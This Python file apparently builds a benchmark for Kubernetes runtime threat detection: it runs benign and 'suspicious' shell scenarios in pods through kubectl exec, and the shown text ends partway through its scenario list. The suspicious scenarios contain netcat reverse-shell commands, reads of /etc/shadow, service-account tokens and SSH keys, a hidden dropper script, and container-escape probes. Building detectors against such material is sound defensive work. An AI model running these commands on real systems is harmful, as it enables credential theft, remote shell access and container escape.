from __future__ import annotations

import subprocess
import time
from typing import Any, Callable
import json

from prototype.scripts.kubectl_helpers import kubectl_exec

DEFAULT_SHELL_TIMEOUT = 15


def _shell_step(label: str, command: str) -> str:
    return (
        f'if {command}; then '
        f'echo "__STEP_OK__:{label}"; '
        f'else rc=$?; echo "__STEP_FAIL__:{label}:$rc"; '
        f'fi'
    )


def _strict_shell_command(command: str) -> str:
    stripped = command.strip()
    if stripped.endswith("|| true"):
        return stripped[:-7].rstrip()
    return stripped


def _netcat_probe_with_fallback() -> str:
    return (
        "sh -c '"
        "nc -z 127.0.0.1 4444 >/dev/null 2>&1"
        " || nc -z kubernetes.default.svc 443 >/dev/null 2>&1"
        " || nc -z 10.96.0.1 443 >/dev/null 2>&1"
        " || true'"
    )


def _remote_exec_with_fallback(payload: str = "/bin/sh") -> str:
    return (
        "sh -c '"
        f"nc -e {payload} 127.0.0.1 4444 >/dev/null 2>&1"
        f" || nc 127.0.0.1 4444 -e {payload} >/dev/null 2>&1"
        " || nc 10.96.0.1 443 </dev/null >/dev/null 2>&1"
        " || true'"
    )


def _k8s_api_contact_with_fallback() -> str:
    return (
        "sh -c '"
        "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local/api >/dev/null 2>&1"
        " || wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/api >/dev/null 2>&1"
        " || nc -z kubernetes.default.svc 443 >/dev/null 2>&1"
        " || nc -z 10.96.0.1 443 >/dev/null 2>&1"
        " || true'"
    )


def _ssh_dir_probe_with_fallback() -> str:
    return (
        "sh -c '"
        "ls -la /root/.ssh >/dev/null 2>&1"
        " || ls -la /etc/ssh >/dev/null 2>&1"
        " || true'"
    )


def _ssh_material_read_with_fallback() -> str:
    return (
        "sh -c '"
        "cat /root/.ssh/authorized_keys >/dev/null 2>&1"
        " || find /etc/ssh -maxdepth 2 -type f >/dev/null 2>&1"
        " || true'"
    )


def _ssh_find_with_fallback() -> str:
    return (
        "sh -c '"
        "find /root/.ssh -maxdepth 2 >/dev/null 2>&1"
        " || find /etc/ssh -maxdepth 2 >/dev/null 2>&1"
        " || true'"
    )


def run_shell(namespace: str, pod_name: str, command: str, timeout: int = DEFAULT_SHELL_TIMEOUT) -> str:
    return kubectl_exec(namespace, pod_name, command, timeout=timeout)


def execute_scenario(namespace: str, pod_name: str, scenario: dict[str, Any]) -> dict[str, Any]:
    started_at = time.time()
    phase_events: list[dict[str, Any]] = []
    execution_parts: list[str] = []

    if "phases" in scenario:
        evaluation_started_at = started_at
        attack_phase_seen = False
        attack_tolerance_s = float(scenario.get("attack_tolerance_s", 0.0))
        for phase in scenario.get("phases", []):
            phase_name = str(phase.get("name", "phase"))
            phase_role = str(phase.get("role", "background"))
            phase_command = str(phase.get("command", "true"))
            phase_timeout = int(phase.get("timeout", 8))
            phase_sleep_after = float(phase.get("sleep_after_s", 0.0))
            phase_started_at = time.time()
            if phase_role == "attack" and not attack_phase_seen:
                evaluation_started_at = max(started_at, phase_started_at - max(0.0, attack_tolerance_s))
                attack_phase_seen = True
            phase_output = run_shell(
                namespace,
                pod_name,
                _shell_step(phase_name, _strict_shell_command(phase_command)),
                timeout=phase_timeout,
            )
            phase_events.append(
                {
                    "name": phase_name,
                    "role": phase_role,
                    "started_at": round(phase_started_at, 6),
                    "timeout": phase_timeout,
                    "output": phase_output[:240],
                }
            )
            execution_parts.append(f"{phase_name}:{phase_output}")
            if phase_sleep_after > 0:
                time.sleep(phase_sleep_after)
        return {
            "started_at": started_at,
            "evaluation_started_at": evaluation_started_at,
            "execution_result": " || ".join(execution_parts)[:1000],
            "phase_events": phase_events,
        }

    runner = scenario["runner"]
    runner_started_at = time.time()
    execution_result = runner(namespace, pod_name)
    runner_finished_at = time.time()
    attack_offset_s = float(scenario.get("attack_offset_s", 0.0))
    attack_tolerance_s = float(scenario.get("attack_tolerance_s", 0.0))
    # For one-shot scenarios, kubectl exec can start the remote command noticeably later
    # than the local subprocess invocation. Anchor evaluation near the end of the runner
    # call so the detection window reflects the actual remote execution interval.
    evaluation_started_at = max(
        started_at + max(0.0, attack_offset_s - attack_tolerance_s),
        runner_finished_at - max(2.0, attack_tolerance_s),
    )
    return {
        "started_at": started_at,
        "evaluation_started_at": evaluation_started_at,
        "execution_result": execution_result,
        "phase_events": [],
    }


def run_benign(namespace: str, pod_name: str) -> str:
    return run_shell(namespace, pod_name, f'{_shell_step("list_etc", "ls /etc >/dev/null 2>&1")}; echo benign')


def run_benign_find_tmp(namespace: str, pod_name: str) -> str:
    return run_shell(namespace, pod_name, _shell_step("find_tmp", "find /tmp -maxdepth 1 >/dev/null 2>&1"))


def run_benign_read_hostname(namespace: str, pod_name: str) -> str:
    return run_shell(namespace, pod_name, _shell_step("read_hostname", "cat /etc/hostname >/dev/null 2>&1"))


def run_benign_serviceaccount_list(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1"),
    )


def run_benign_serviceaccount_cert_read(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("serviceaccount_ca_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1"),
    )


def run_benign_serviceaccount_namespace_read(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("serviceaccount_namespace_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1"),
    )


def run_benign_web_fetch(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("web_fetch", "wget -T 2 -O - http://example.com >/dev/null 2>&1"),
    )


def run_benign_serviceaccount_token_env(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step(
            "serviceaccount_token_presence",
            "test -s /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1",
        ),
    )


def run_benign_k8s_version_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step(
            "k8s_version_probe",
            "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1",
        ),
    )


def run_benign_netcat_port_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("netcat_port_probe", "nc -z 127.0.0.1 443 >/dev/null 2>&1"),
    )


def run_benign_root_home_list(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("root_home_list", "ls /root >/dev/null 2>&1"),
    )


def run_escape(namespace: str, pod_name: str) -> str:
    return run_shell(namespace, pod_name, _shell_step("read_shadow", "cat /etc/shadow >/dev/null 2>&1"))


def run_serviceaccount_token_read(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_token_cat", "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_token_head", "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        "sleep 1",
    )


def run_serviceaccount_token_head(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_token_head", "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; sleep 1',
    )


def run_ssh_material_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("ssh_material_probe", "find /root/.ssh -maxdepth 2 >/dev/null 2>&1")}; sleep 1',
    )


def run_ssh_directory_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("ssh_directory_probe", "ls -la /root/.ssh >/dev/null 2>&1"),
    )


def run_ssh_file_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("ssh_file_probe", "cat /root/.ssh/authorized_keys >/dev/null 2>&1"),
    )


def run_lateral(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_cluster_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local >/dev/null 2>&1")}',
    )


def run_direct_k8s_api_contact(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step(
            "k8s_api_contact",
            "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local/api >/dev/null 2>&1",
        ),
    )


def run_mining(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("netcat_exec", "nc -e /bin/sh 127.0.0.1 4444 >/dev/null 2>&1"),
    )


def run_mining_alt(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("netcat_exec_variant", "nc 127.0.0.1 4444 -e /bin/echo >/dev/null 2>&1"),
    )


def run_stealth(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        _shell_step("search_private_keys", "find / -name id_rsa >/dev/null 2>&1"),
    )


def run_benign_admin_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_namespace_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_version_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1")}; '
        f'{_shell_step("netcat_port_probe", "nc -z 127.0.0.1 443 >/dev/null 2>&1")}',
        timeout=8,
    )


def run_benign_diagnostic_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("read_hostname", "cat /etc/hostname >/dev/null 2>&1")}; '
        f'{_shell_step("find_tmp", "find /tmp -maxdepth 1 >/dev/null 2>&1")}; '
        f'{_shell_step("web_fetch", "wget -T 2 -O - http://example.com >/dev/null 2>&1")}; '
        f'{_shell_step("root_home_list", "ls /root >/dev/null 2>&1")}',
        timeout=8,
    )


def run_token_recon_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_token_head", "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_cluster_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local >/dev/null 2>&1")}',
        timeout=8,
    )


def run_ssh_recon_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("ssh_directory_probe", "ls -la /root/.ssh >/dev/null 2>&1")}; '
        f'{_shell_step("ssh_file_probe", "cat /root/.ssh/authorized_keys >/dev/null 2>&1")}; '
        f'{_shell_step("search_private_keys", "find / -name id_rsa >/dev/null 2>&1")}',
        timeout=8,
    )


def run_remote_exec_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("which_nc", "which nc >/dev/null 2>&1")}; '
        f'{_shell_step("probe_nc", "nc -z 127.0.0.1 4444 >/dev/null 2>&1")}; '
        f'{_shell_step("remote_exec", "nc -e /bin/sh 127.0.0.1 4444 >/dev/null 2>&1")}',
        timeout=8,
    )


def run_benign_shared_sa_admin_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_ca_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_version_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1")}; '
        f'{_shell_step("readyz_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1")}',
        timeout=10,
    )


def run_suspicious_shared_sa_lateral_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_token_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_api_contact", _k8s_api_contact_with_fallback())}; '
        f'{_shell_step("external_fetch", "wget -T 2 -O - http://example.com >/dev/null 2>&1")}; '
        f'{_shell_step("post_idle", "sleep 2")}',
        timeout=10,
    )


def run_credential_to_external_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_token_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        f'{_shell_step("external_fetch", "wget -T 2 -O - http://example.com >/dev/null 2>&1")}; '
        f'{_shell_step("external_fetch_repeat", "wget -T 2 -O - http://example.com >/dev/null 2>&1")}; '
        f'{_shell_step("external_probe", "nc -z 8.8.8.8 53 >/dev/null 2>&1")}; '
        f'{_shell_step("post_idle", "sleep 2")}',
        timeout=10,
    )


def run_benign_credential_audit_chain(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_list", "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_ca_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_token_presence", "test -s /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_version_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1")}',
        timeout=10,
    )


def run_benign_peer_workload_refresh(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("readyz_probe", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1")}; '
        f'{_shell_step("serviceaccount_namespace_read", "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1")}; '
        f'{_shell_step("web_fetch", "wget -T 2 -O - http://example.com >/dev/null 2>&1")}',
        timeout=10,
    )


def run_suspicious_peer_propagation(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("serviceaccount_token_head", "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1")}; '
        f'{_shell_step("k8s_api_contact", "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local/api >/dev/null 2>&1")}; '
        f'{_shell_step("external_fetch", "wget -T 2 -O - http://example.com >/dev/null 2>&1")}; '
        f'{_shell_step("peer_probe", "nc -z 10.96.0.1 443 >/dev/null 2>&1")}',
        timeout=10,
    )


def run_dropper_writable_exec(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("drop_script", "printf \'#!/bin/sh\\necho dropped\\n\' > /tmp/.cache-updater.sh")}; '
        f'{_shell_step("chmod_script", "chmod +x /tmp/.cache-updater.sh >/dev/null 2>&1")}; '
        f'{_shell_step("exec_script", "/tmp/.cache-updater.sh >/dev/null 2>&1")}',
        timeout=10,
    )


def run_benign_temp_script_maintenance(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("write_temp_script", "printf \'#!/bin/sh\\necho maintenance\\n\' > /tmp/maintenance-check.sh")}; '
        f'{_shell_step("chmod_temp_script", "chmod +x /tmp/maintenance-check.sh >/dev/null 2>&1")}; '
        f'{_shell_step("exec_temp_script", "/tmp/maintenance-check.sh >/dev/null 2>&1")}; '
        f'{_shell_step("cleanup_temp_script", "rm -f /tmp/maintenance-check.sh >/dev/null 2>&1")}',
        timeout=10,
    )


def run_host_sensitive_path_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("proc_root_probe", "ls /proc/1/root >/dev/null 2>&1")}; '
        f'{_shell_step("proc_cgroup_read", "cat /proc/1/cgroup >/dev/null 2>&1")}; '
        f'{_shell_step("host_path_probe", "ls /host >/dev/null 2>&1")}',
        timeout=10,
    )


def run_namespace_tooling_probe(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        f'{_shell_step("which_nsenter", "which nsenter >/dev/null 2>&1")}; '
        f'{_shell_step("which_chroot", "which chroot >/dev/null 2>&1")}; '
        f'{_shell_step("proc_ns_probe", "ls /proc/1/ns >/dev/null 2>&1")}; '
        f'{_shell_step("proc_root_link", "readlink /proc/1/root >/dev/null 2>&1")}',
        timeout=10,
    )


def run_benign_background_trace(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        "ls /etc >/dev/null 2>&1 || true; "
        "sleep 1; "
        "cat /etc/hostname >/dev/null 2>&1 || true; "
        "sleep 1; "
        "find /tmp -maxdepth 1 >/dev/null 2>&1 || true; "
        "sleep 1; "
        "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true; "
        "sleep 1; "
        "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true; "
        "sleep 1; "
        "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true",
        timeout=12,
    )


def run_benign_control_plane_trace(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true; "
        "sleep 1; "
        "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true; "
        "sleep 1; "
        "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); "
        "test -n \"$TOKEN\" >/dev/null 2>&1 || true; "
        "sleep 1; "
        "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true; "
        "sleep 1; "
        "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true",
        timeout=12,
    )


def run_token_attack_trace(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true; "
        "sleep 1; "
        "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true; "
        "sleep 1; "
        "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true; "
        "sleep 1; "
        "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc.cluster.local >/dev/null 2>&1 || true; "
        "sleep 1; "
        "ls /tmp >/dev/null 2>&1 || true",
        timeout=12,
    )


def run_ssh_attack_trace(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        "cat /etc/hostname >/dev/null 2>&1 || true; "
        "sleep 1; "
        "ls /root >/dev/null 2>&1 || true; "
        "sleep 1; "
        "ls -la /root/.ssh >/dev/null 2>&1 || true; "
        "sleep 1; "
        "cat /root/.ssh/authorized_keys >/dev/null 2>&1 || true; "
        "sleep 1; "
        "find / -name id_rsa >/dev/null 2>&1 || true",
        timeout=12,
    )


def run_remote_exec_trace(namespace: str, pod_name: str) -> str:
    return run_shell(
        namespace,
        pod_name,
        "ls /etc >/dev/null 2>&1 || true; "
        "sleep 1; "
        "nc -z 127.0.0.1 4444 >/dev/null 2>&1 || true; "
        "sleep 1; "
        "which nc >/dev/null 2>&1 || true; "
        "sleep 1; "
        "nc -e /bin/sh 127.0.0.1 4444 >/dev/null 2>&1 || true; "
        "sleep 1; "
        "echo done >/dev/null 2>&1 || true",
        timeout=12,
    )


def build_scenarios() -> list[dict[str, Any]]:
    scenarios = [
        {
            "scenario_id": "benign-shell",
            "label": "benign",
            "family": "benign_shell",
            "subfamily": "interactive_shell",
            "difficulty": "baseline",
            "runner": run_benign,
        },
        {
            "scenario_id": "benign-find-tmp",
            "label": "benign",
            "family": "benign_fs_scan",
            "subfamily": "tmp_inventory",
            "difficulty": "baseline",
            "runner": run_benign_find_tmp,
        },
        {
            "scenario_id": "benign-read-hostname",
            "label": "benign",
            "family": "benign_file_read",
            "subfamily": "system_identity",
            "difficulty": "baseline",
            "runner": run_benign_read_hostname,
        },
        {
            "scenario_id": "benign-serviceaccount-list",
            "label": "benign",
            "family": "benign_k8s_context",
            "subfamily": "serviceaccount_inventory",
            "difficulty": "stress",
            "runner": run_benign_serviceaccount_list,
        },
        {
            "scenario_id": "benign-serviceaccount-cert-read",
            "label": "benign",
            "family": "benign_k8s_context",
            "subfamily": "serviceaccount_ca_read",
            "difficulty": "stress",
            "runner": run_benign_serviceaccount_cert_read,
        },
        {
            "scenario_id": "benign-serviceaccount-namespace-read",
            "label": "benign",
            "family": "benign_k8s_context",
            "subfamily": "serviceaccount_namespace_read",
            "difficulty": "stress",
            "runner": run_benign_serviceaccount_namespace_read,
        },
        {
            "scenario_id": "benign-web-fetch",
            "label": "benign",
            "family": "benign_web_access",
            "subfamily": "external_http_fetch",
            "difficulty": "stress",
            "runner": run_benign_web_fetch,
        },
        {
            "scenario_id": "benign-serviceaccount-token-env",
            "label": "benign",
            "family": "benign_k8s_context",
            "subfamily": "serviceaccount_token_presence",
            "difficulty": "stress",
            "runner": run_benign_serviceaccount_token_env,
        },
        {
            "scenario_id": "benign-k8s-version-probe",
            "label": "benign",
            "family": "benign_control_plane_access",
            "subfamily": "k8s_version_probe",
            "difficulty": "stress",
            "pod_labels": {
                "app": "ops-probe",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
            },
            "runner": run_benign_k8s_version_probe,
        },
        {
            "scenario_id": "benign-netcat-port-probe",
            "label": "benign",
            "family": "benign_network_probe",
            "subfamily": "netcat_port_probe",
            "difficulty": "stress",
            "runner": run_benign_netcat_port_probe,
        },
        {
            "scenario_id": "benign-root-home-list",
            "label": "benign",
            "family": "benign_file_read",
            "subfamily": "root_home_inventory",
            "difficulty": "baseline",
            "runner": run_benign_root_home_list,
        },
        {
            "scenario_id": "benign-admin-chain",
            "label": "benign",
            "family": "benign_admin_sequence",
            "subfamily": "k8s_inventory_and_probe_chain",
            "difficulty": "stress",
            "runner": run_benign_admin_chain,
        },
        {
            "scenario_id": "benign-diagnostic-chain",
            "label": "benign",
            "family": "benign_admin_sequence",
            "subfamily": "diagnostic_mixed_chain",
            "difficulty": "stress",
            "runner": run_benign_diagnostic_chain,
        },
        {
            "scenario_id": "benign-shared-sa-admin-chain",
            "label": "benign",
            "family": "graph_value",
            "subfamily": "shared_serviceaccount_admin_chain",
            "difficulty": "stress",
            "benchmark_block": "graph_value",
            "service_account": "shared-ops",
            "pod_labels": {
                "app": "shared-ops",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
            },
            "runner": run_benign_shared_sa_admin_chain,
        },
        {
            "scenario_id": "suspicious-shared-sa-lateral-chain",
            "label": "suspicious",
            "family": "graph_value",
            "subfamily": "shared_serviceaccount_lateral_chain",
            "benchmark_block": "graph_value",
            "attack_tolerance_s": 1.5,
            "detection_window": 12.0,
            "service_account": "shared-ops",
            "pod_labels": {
                "app": "shared-ops",
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
            "runner": run_suspicious_shared_sa_lateral_chain,
        },
        {
            "scenario_id": "credential-to-external-chain",
            "label": "suspicious",
            "family": "graph_value",
            "subfamily": "credential_to_external_chain",
            "benchmark_block": "graph_value",
            "attack_tolerance_s": 1.5,
            "detection_window": 12.0,
            "pod_labels": {
                "app": "graph-value",
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
            "runner": run_credential_to_external_chain,
        },
        {
            "scenario_id": "benign-credential-audit-chain",
            "label": "benign",
            "family": "graph_value",
            "subfamily": "credential_audit_without_followup",
            "difficulty": "stress",
            "benchmark_block": "graph_value",
            "pod_labels": {
                "app": "graph-value",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "runner": run_benign_credential_audit_chain,
        },
        {
            "scenario_id": "benign-peer-workload-refresh",
            "label": "benign",
            "family": "graph_value",
            "subfamily": "peer_workload_refresh",
            "difficulty": "stress",
            "benchmark_block": "graph_value",
            "service_account": "shared-peer",
            "pod_labels": {
                "app": "peer-refresh",
                "thesis.role": "maintenance",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
            },
            "runner": run_benign_peer_workload_refresh,
        },
        {
            "scenario_id": "suspicious-peer-propagation",
            "label": "suspicious",
            "family": "graph_value",
            "subfamily": "peer_workload_propagation",
            "benchmark_block": "graph_value",
            "service_account": "shared-peer",
            "pod_labels": {
                "app": "peer-refresh",
                "thesis.role": "worker",
                "thesis.lifecycle": "steady",
            },
            "runner": run_suspicious_peer_propagation,
        },
        {
            "scenario_id": "dropper-writable-exec",
            "label": "suspicious",
            "family": "graph_value",
            "subfamily": "writable_path_execution",
            "benchmark_block": "graph_value",
            "runner": run_dropper_writable_exec,
        },
        {
            "scenario_id": "benign-temp-script-maintenance",
            "label": "benign",
            "family": "graph_value",
            "subfamily": "benign_temp_script_maintenance",
            "difficulty": "stress",
            "benchmark_block": "graph_value",
            "runner": run_benign_temp_script_maintenance,
        },
        {
            "scenario_id": "host-sensitive-path-probe",
            "label": "suspicious",
            "family": "graph_value",
            "subfamily": "host_path_escape_analog",
            "benchmark_block": "graph_value",
            "runner": run_host_sensitive_path_probe,
        },
        {
            "scenario_id": "namespace-tooling-probe",
            "label": "suspicious",
            "family": "graph_value",
            "subfamily": "namespace_tooling_escape_analog",
            "benchmark_block": "graph_value",
            "runner": run_namespace_tooling_probe,
        },
        {
            "scenario_id": "startup-token-read-context",
            "label": "benign",
            "family": "context_sensitive",
            "subfamily": "same_token_read_expected_startup_context",
            "benchmark_block": "macro_value",
            "runner": run_serviceaccount_token_read,
            "pod_labels": {
                "thesis.role": "maintenance",
                "thesis.lifecycle": "startup",
                "thesis.expected_k8s_credentials_access": "true",
            },
        },
        {
            "scenario_id": "steady-token-read-context",
            "label": "suspicious",
            "family": "context_sensitive",
            "subfamily": "same_token_read_unexpected_steady_context",
            "benchmark_block": "macro_value",
            "runner": run_serviceaccount_token_read,
            "pod_labels": {
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
        },
        {
            "scenario_id": "maintenance-api-contact-context",
            "label": "benign",
            "family": "context_sensitive",
            "subfamily": "same_api_contact_expected_maintenance_context",
            "benchmark_block": "macro_value",
            "runner": run_direct_k8s_api_contact,
            "pod_labels": {
                "thesis.role": "maintenance",
                "thesis.expected_control_plane_access": "true",
                "thesis.lifecycle": "steady",
            },
        },
        {
            "scenario_id": "webapp-api-contact-context",
            "label": "suspicious",
            "family": "context_sensitive",
            "subfamily": "same_api_contact_unexpected_webapp_context",
            "benchmark_block": "macro_value",
            "runner": run_direct_k8s_api_contact,
            "pod_labels": {
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
        },
        {
            "scenario_id": "maintenance-token-audit-trace",
            "label": "benign",
            "family": "context_sensitive",
            "subfamily": "long_idle_expected_token_audit_context",
            "benchmark_block": "macro_value",
            "pod_labels": {
                "thesis.role": "maintenance",
                "thesis.lifecycle": "startup",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "boot_inventory", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_namespace", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 6", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "audit_token", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "audit_api", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.0},
                {"name": "post_readyz", "role": "post", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_host", "role": "post", "command": "cat /etc/hostname >/dev/null 2>&1 || true"},
            ],
            "detection_window": 18.0,
        },
        {
            "scenario_id": "webapp-token-audit-trace",
            "label": "suspicious",
            "family": "context_sensitive",
            "subfamily": "long_idle_unexpected_token_audit_context",
            "benchmark_block": "macro_value",
            "attack_tolerance_s": 1.5,
            "pod_labels": {
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
            "phases": [
                {"name": "boot_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
